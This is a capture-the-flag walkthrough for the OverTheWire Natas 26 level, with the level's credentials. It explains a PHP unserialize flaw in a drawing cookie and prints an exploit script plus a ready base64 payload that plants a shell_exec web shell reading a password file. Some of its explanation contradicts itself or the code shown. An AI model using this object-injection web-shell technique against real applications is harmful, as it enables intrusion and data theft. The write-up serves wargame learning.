**Level info**
**URL** : http://natas26.natas.labs.overthewire.org/
**username** : natas26
**password** : cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE

**Previous level** : [[Natas 25 → 26 Walkthrough]]

After logging in, the main page should look like this:

![[natas26 main.png]]

We see four boxes with X, Y coordinates and a `Draw` button. We assume that there is a picture created with those coordinates. To see if that is true we take a look at the source code :

```php
<?php
// sry, this is ugly as hell.
// cheers kaliman ;)
// - morla
class Logger{
	private $logFile;
	private $initMsg;
	private $exitMsg;
	
	function __construct($file){
		// initialise variables
		$this->initMsg="#--session started--#\n";
		$this->exitMsg="#--session end--#\n";
		$this->logFile = "/tmp/natas26_" . $file . ".log";
		
		// write initial message
		$fd=fopen($this->logFile,"a+");
		fwrite($fd,$this->initMsg);
		fclose($fd);
	}  
	
	function log($msg){
		$fd=fopen($this->logFile,"a+");
		fwrite($fd,$msg."\n");
		fclose($fd);
	}
	function __destruct(){
		// write exit message
		$fd=fopen($this->logFile,"a+");
		fwrite($fd,$this->exitMsg);
		fclose($fd);
	}
}

function showImage($filename){
	if(file_exists($filename))
		echo "<img src=\"$filename\">";
}  

function drawImage($filename){
	$img=imagecreatetruecolor(400,300);
	drawFromUserdata($img);
	imagepng($img,$filename);
	imagedestroy($img);
}

function drawFromUserdata($img){
	if( array_key_exists("x1", $_GET) && array_key_exists("y1", $_GET) && array_key_exists("x2", $_GET) && array_key_exists("y2", $_GET)){
		
		$color=imagecolorallocate($img,0xff,0x12,0x1c);
		imageline($img,$_GET["x1"], $_GET["y1"],
		$_GET["x2"], $_GET["y2"], $color);
	}
		
	if (array_key_exists("drawing", $_COOKIE)){
		$drawing=unserialize(base64_decode($_COOKIE["drawing"]));
		if($drawing)
			foreach($drawing as $object)
				if( array_key_exists("x1", $object) &&
					array_key_exists("y1", $object) &&
					array_key_exists("x2", $object) &&
					array_key_exists("y2", $object)){
						
					$color=imagecolorallocate($img,0xff,0x12,0x1c);
					imageline($img,$object["x1"],$object["y1"],
						$object["x2"] ,$object["y2"] ,$color);
				}
	}
}

function storeData(){
	$new_object=array();
	
	if(array_key_exists("x1", $_GET) && array_key_exists("y1", $_GET) &&
		array_key_exists("x2", $_GET) && array_key_exists("y2", $_GET)){
		$new_object["x1"]=$_GET["x1"];
		$new_object["y1"]=$_GET["y1"];
		$new_object["x2"]=$_GET["x2"];
		$new_object["y2"]=$_GET["y2"];
	}
	
	if (array_key_exists("drawing", $_COOKIE)){
			$drawing=unserialize(base64_decode($_COOKIE["drawing"]));
	}
	else{	
		// create new array	
		$drawing=array();
	}
		
	$drawing[]=$new_object;
	setcookie("drawing",base64_encode(serialize($drawing)));
}
?>

<?php
session_start();

if (array_key_exists("drawing", $_COOKIE) || ( array_key_exists("x1", $_GET) && array_key_exists("y1", $_GET) && array_key_exists("x2", $_GET) && array_key_exists("y2", $_GET))){
	$imgfile="img/natas26_" . session_id() .".png";
	drawImage($imgfile);
	showImage($imgfile);
	storeData();
}

?>
```

From the source code we understand the following things :

1)  A custom [Logger class](https://www.php.net/manual/uk/language.oop5.anonymous.php) writes logs to `/tmp/natas26_<filename>.log`, and each session gets its own `.png` image file because of the naming. 
2) It lets users draw red lines on an image using coordinates `( x1, y1, x2, y2 )` passed via URL, then the data is stored in a cookie, named `Drawing`, using the `serialize()` function. 
3) After writing new coordinates or refreshing the page, the code `unserializes` the previous values and redraws the image with both the new input and all the old ones, then it updates the cookie and writes it to the `.log` file using the [Logger class](https://www.php.net/manual/uk/language.oop5.anonymous.php). 
4) The application's Logger class contains a dangerous [destruct()](https://www.php.net/manual/en/language.oop5.decon.php) method that performs unrestricted file operations without validating the target path or content.

To solve this level we can take advantage of the serialized drawing cookie and inject a logger object to manipulate the code to reveal us the password to the next level. 

Firstly i made a `.php` script that created a new `Logger` class and modifying the values of the  Private `$logFile` and `$exitMsg` properties to make the server write files anywhere in the filesystem with same permissions as the web server. Then we need to serialize the output to inject it in the drawing cookie value.

The code i wrote is the following, you can use my code and get your password because the injected object is different for all users because each `PHPSESSID` will give a different result :

```php
<?php 

class Logger {
    private $logFile;
    private $exitMsg;
    
	//here we will change the properties of exitMsg and logFile which were private previously
    function __construct(){
        $this->exitMsg= "<?php echo shell_exec('cat /etc/natas_webpass/natas27'); ?>";
        $this->logFile = "/var/www/natas/natas26/img/natas26_shell.php"; //this will be the path we will insert to the url to get the password
    }
}

$logger = new Logger(); //this makes a new object
echo base64_encode(serialize($logger)); //this serializes the object
```

After running the code we should get a serialized object ready to be injected to the drawing cookie. 

The output is the same for everyone so you can copy this straight up from here if you don't want to make the `.php` file. 

`Tzo2OiJMb2dnZXIiOjI6e3M6MTU6IgBMb2dnZXIAbG9nRmlsZSI7czo0NDoiL3Zhci93d3cvbmF0YXMvbmF0YXMyNi9pbWcvbmF0YXMyNl9zaGVsbC5waHAiO3M6MTU6IgBMb2dnZXIAZXhpdE1zZyI7czo1OToiPD9waHAgZWNobyBzaGVsbF9leGVjKCdjYXQgL2V0Yy9uYXRhc193ZWJwYXNzL25hdGFzMjcnKTsgPz4iO30=`

Now we paste the output in the drawing cookie value :

![[natas26 pasted cookie.png]]

Then we reload the page and we insert the path from the `$logFile` in the URL mine was `/img/natas26_shell.php` . Then we refresh the site and the page we get should look something like this :

![[natas26 final.png]]

And there you have it, enjoy the next level.